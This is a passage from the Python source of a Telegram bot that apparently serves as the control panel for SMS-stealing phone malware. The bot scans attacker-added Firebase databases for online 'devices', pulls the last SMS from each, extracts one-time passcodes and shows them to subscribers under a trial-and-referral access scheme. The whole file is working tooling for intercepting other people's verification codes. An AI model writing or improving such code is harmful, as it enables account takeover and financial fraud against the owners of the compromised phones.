            index = int(data.split(":", 1)[1])
            removed = REQUIRED_CHANNELS.pop(index)
            _save_required_channels()
            await q.edit_message_text(
                f"✅ Removed: <code>{_esc(removed.get('label', removed.get('id')))}</code>",
                parse_mode="HTML",
                reply_markup=admin_channels_kb(),
            )
        except (ValueError, IndexError):
            await q.answer("Invalid channel.", show_alert=True)
        return


# ============================================================
# SMS VIEW (HTML — SAFE)
# ============================================================
async def _show_sms_safe(q, info: dict, device_id: str, updated_at: Optional[str] = None):
    fb_url = info.get("fb_url", "")
    real_cid = info.get("real_cid", device_id)
    tag = info.get("fb_tag", "?")

    if not fb_url:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(q.from_user.id, parsed_tag)
        if not fb_url:
            await _safe_edit_callback_message(
                q,
                "❌ <b>Device info missing.</b>\n\nPlease tap REFRESH.",
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup(
                    [
                        [
                            InlineKeyboardButton(
                                "🔄 REFRESH", callback_data="scan_active"
                            )
                        ],
                        [
                            InlineKeyboardButton(
                                "🎲 GENERATE AGAIN",
                                callback_data="generate_number",
                            )
                        ],
                    ]
                ),
            )
            return
        real_cid = parsed_cid
        tag = parsed_tag

    try:
        await _safe_edit_callback_message(q, "⏳ Fetching SMS...")
    except Exception:
        pass

    pairs = await fetch_last_sms(fb_url, real_cid, limit=FB_MESSAGES_LIMIT)

    if not pairs:
        await _safe_edit_callback_message(
            q,
            f"📭 <b>No SMS records found.</b>\n\n"
            f"🌐 Firebase: <code>{_esc(tag)}</code>\n"
            f"📱 Device: <code>{_esc(real_cid)}</code>",
            parse_mode="HTML",
            reply_markup=sms_view_kb(device_id),
        )
        return

    lines = [
        f"📩 <b>LAST {len(pairs)} SMS</b>",
        "",
        "━━━━━━━━━━━━━━━━━━━━━━━",
        f"🌐 Firebase: <code>{_esc(tag)}</code>",
        f"📱 Device: <code>{_esc(real_cid)}</code>",
        "━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    circled_numbers = ("①", "②", "③", "④", "⑤")
    for i, (ts_key, m) in enumerate(pairs, 1):
        sender = _extract_msg_sender(m)
        body = _extract_msg_body(m)
        when = _extract_msg_time(m, ts_key)
        otp = _extract_otp(body)
        if not body:
            body = "(no message body)"
        lines.append("")
        lines.append(f"{circled_numbers[i-1] if i <= 5 else f'{i}.'} {_esc(sender)}")
        lines.append(f"🕒 {_esc(when)}")
        lines.append("")
        lines.append(_esc(body))
        if otp:
            lines.append("")
            lines.append(f"🔑 OTP: <code>{_esc(otp)}</code>")
    lines.append("")
    lines.append("━━━━━━━━━━━━━━━━━━━━━━━")
    text = "\n".join(lines)
    await _safe_edit_callback_message(
        q, text, parse_mode="HTML", reply_markup=sms_view_kb(device_id)
    )


# ============================================================
# USER CALLBACKS
# ============================================================
async def scan_active_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    q = update.callback_query
    await q.answer("Scanning...")
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    touch_sms_monitor(uid)

    if not global_fb_list:
        await _safe_edit_callback_message(
            q,
            "⚠️ <b>No Firebase configured.</b>\n\nAdmin has not added any Firebase yet.",
            parse_mode="HTML",
            reply_markup=connect_inline_kb(),
        )
        return

    try:
        await refresh_global_device_cache()
    except Exception as exc:
        logger.error("scan_active refresh failed: %s", exc)

    sess["fb_list"] = list(global_fb_list)
    sess["devices"] = dict(global_device_cache.get("devices") or {})
    sess["online_count"] = int(global_device_cache.get("online_count", 0) or 0)
    sess["offline_count"] = int(global_device_cache.get("offline_count", 0) or 0)
    sess["total_count"] = sess["online_count"] + sess["offline_count"]
    sess["device_page"] = 0

    if not sess["devices"]:
        await _safe_edit_callback_message(
            q,
            f"⚠️ <b>No online numbers available.</b>\n\n"
            f"🟢 Online: <code>{sess['online_count']}</code>\n"
            f"🔴 Offline: <code>{sess['offline_count']}</code>",
            parse_mode="HTML",
            reply_markup=connect_inline_kb(),
        )
        return

    await _show_cached_device_list(q, sess)


async def device_list_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    touch_sms_monitor(uid)
    if not sess.get("devices"):
        await scan_active_callback(update, context)
        return
    await _show_cached_device_list(q, sess)


async def device_page_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    touch_sms_monitor(uid)
    try:
        page = int(q.data.split(":", 1)[1])
    except Exception:
        page = 0
    sess["device_page"] = page
    await _show_cached_device_list(q, sess)


async def device_view_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    touch_sms_monitor(uid)
    device_id = q.data.split(":", 1)[1]
    await _show_device_view(q, sess, device_id)


async def sms_view_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    touch_sms_monitor(uid)
    device_id = q.data.split(":", 1)[1]
    info = sess.get("devices", {}).get(device_id) or {}
    if not info:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(uid, parsed_tag)
        if fb_url:
            info = {
                "fb_url": fb_url,
                "fb_tag": parsed_tag,
                "real_cid": parsed_cid,
                "phone": "",
                "online": True,
                "raw": {},
            }
            sess.setdefault("devices", {})[device_id] = info
        else:
            await _safe_edit_callback_message(
                q,
                "❌ <b>Device not found.</b>\n\nPlease tap REFRESH.",
                parse_mode="HTML",
                reply_markup=connect_inline_kb(),
            )
            return
    await _show_sms_safe(q, info, device_id)


async def sms_refresh_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    await sms_view_callback(update, context)


async def sms_monitor_stop_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    device_id = q.data.split(":", 1)[1]
    stop_sms_monitor(uid)
    await _safe_edit_callback_message(
        q,
        "⛔ <b>SMS Monitor Stopped</b>\n\nTap GENERATE NUMBER to start again.",
        parse_mode="HTML",
        reply_markup=device_actions_kb(device_id, "online"),
    )


async def menu_back_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    touch_sms_monitor(uid)
    text = _bold_blockquote(
        build_welcome_caption_joined(q.from_user.first_name or "User", uid)
    )
    await _safe_edit_callback_message(
        q,
        text,
        parse_mode="HTML",
        reply_markup=connect_inline_kb(),
    )


async def manage_firebase_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    if not sess.get("fb_list"):
        sess["fb_list"] = list(global_fb_list)
    await _safe_edit_callback_message(
        q,
        "🔗 <b>Manage Firebase</b>\n\nSelect a Firebase to view or delete.",
        parse_mode="HTML",
        reply_markup=manage_fb_kb(uid),
    )


async def add_fb_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    sess["awaiting_fb_add"] = True
    await _safe_edit_callback_message(
        q,
        "➕ <b>Add Firebase</b>\n\nSend Firebase Realtime Database URL.\n"
        "Example: <code>https://xxx-default-rtdb.firebaseio.com</code>",
        parse_mode="HTML",
        reply_markup=manage_fb_kb(uid),
    )


async def scan_fb_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer("Scanning...")
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    touch_sms_monitor(uid)
    try:
        idx = int(q.data.split(":", 1)[1])
    except Exception:
        idx = -1
    fb_list = sess.get("fb_list") or list(global_fb_list)
    if idx < 0 or idx >= len(fb_list):
        await _safe_edit_callback_message(
            q,
            "❌ Invalid Firebase.",
            parse_mode="HTML",
            reply_markup=manage_fb_kb(uid),
        )
        return
    url, tag = fb_list[idx]
    await _safe_edit_callback_message(
        q, f"⏳ Scanning <code>{_esc(tag)}</code>...", parse_mode="HTML"
    )
    devices = await fetch_devices_from_one(url, tag, only_online=True)
    online, offline = await fetch_counts_from_one(url, tag)
    sess["devices"] = devices or {}
    sess["online_count"] = len(devices or {})
    sess["offline_count"] = offline
    sess["total_count"] = sess["online_count"] + offline
    sess["device_page"] = 0
    sess["fb_list"] = fb_list
    await _show_cached_device_list(q, sess)


async def delete_fb_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    try:
        idx = int(q.data.split(":", 1)[1])
        fb_list = sess.get("fb_list", [])
        if 0 <= idx < len(fb_list):
            fb_list.pop(idx)
    except Exception:
        pass
    await _safe_edit_callback_message(
        q,
        "🗑 Firebase removed.",
        parse_mode="HTML",
        reply_markup=manage_fb_kb(uid),
    )


# ============================================================
# MAINTENANCE LOOP
# ============================================================
async def _maintenance_loop(bot):
    while True:
        try:
            await asyncio.sleep(ACCESS_CHECK_INTERVAL)
            gc.collect()
            for uid, task in list(sms_monitor_tasks.items()):
                if task.done():
                    sms_monitor_tasks.pop(uid, None)
            for uid in list(sms_monitor_state.keys()):
                if uid in ADMIN_IDS:
                    continue
                if not has_access(uid):
                    stop_sms_monitor(uid)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("maintenance loop: %s", exc)


async def _post_init(app):
    global BOT_USERNAME
    try:
        me = await app.bot.get_me()
        if me.username:
            BOT_USERNAME = me.username
    except Exception:
        pass
    logger.info("%s started. Username: @%s", BRAND_NAME, BOT_USERNAME)
    asyncio.create_task(_maintenance_loop(app.bot))
    asyncio.create_task(_global_device_refresh_loop())


async def _post_stop(app):
    for task in list(sms_monitor_tasks.values()):
        if not task.done():
            task.cancel()
    if sms_monitor_tasks:
        await asyncio.gather(
            *sms_monitor_tasks.values(), return_exceptions=True
        )
    sms_monitor_tasks.clear()
    sms_monitor_state.clear()
    logger.info("Shutdown complete.")


async def _error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error("Handler error: %s", context.error)


# ============================================================
# CALLBACK ROUTER
# ============================================================
async def callback_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    data = q.data or ""
    logger.info("[CALLBACK] data=%s uid=%s", data, q.from_user.id)

    if data == "force_verify":
        await force_verify_callback(update, context)
        return
    if data == "noop":
        await q.answer()
        return

    if data.startswith("admin_"):
        await admin_callback(update, context)
        return

    if data == "generate_number":
        await generate_number_callback(update, context)
        return
    if data == "scan_active":
        await scan_active_callback(update, context)
        return
    if data == "device_list":
        await device_list_callback(update, context)
        return
    if data == "menu_back":
        await menu_back_callback(update, context)
        return
    if data.startswith("devpage:"):
        await device_page_callback(update, context)
        return
    if data.startswith("dev:"):
        await device_view_callback(update, context)
        return
    if data.startswith("sms:"):
        await sms_view_callback(update, context)
        return
    if data.startswith("sms_refresh:"):
        await sms_refresh_callback(update, context)
        return
    if data.startswith("smsmon_stop:"):
        await sms_monitor_stop_callback(update, context)
        return
    if data == "manage_firebase":
        await manage_firebase_callback(update, context)
        return
    if data.startswith("scan_fb:"):
        await scan_fb_callback(update, context)
        return
    if data.startswith("delete_fb:"):
        await delete_fb_callback(update, context)
        return
    if data == "add_fb":
        await add_fb_callback(update, context)
        return
    if data.startswith("fbnoop:"):
        await q.answer()
        return

    await q.answer()


# ============================================================
# MAIN
# ============================================================
def main():
    global bot_instance
    print("=" * 60)
    print(f"  {BRAND_NAME}")
    print(f"  Admins: {ADMIN_IDS}")
    print(f"  Max Firebases: {MAX_FIREBASES}")
    print(
        f"  Trial: {NEW_USER_TRIAL_MINUTES} min | Referral: {format_duration_seconds(REFERRAL_SECONDS)}"
    )
    print("=" * 60)

    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_init(_post_init)
        .post_stop(_post_stop)
        .build()
    )
    bot_instance = app.bot

    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("admin", admin_cmd))
    app.add_handler(CallbackQueryHandler(callback_router))
    app.add_handler(
        MessageHandler(filters.TEXT & ~filters.COMMAND, text_router)
    )

    app.add_error_handler(_error_handler)

    app.run_polling(
        allowed_updates=Update.ALL_TYPES,
        drop_pending_updates=False,
        close_loop=False,
    )


if __name__ == "__main__":
    main()
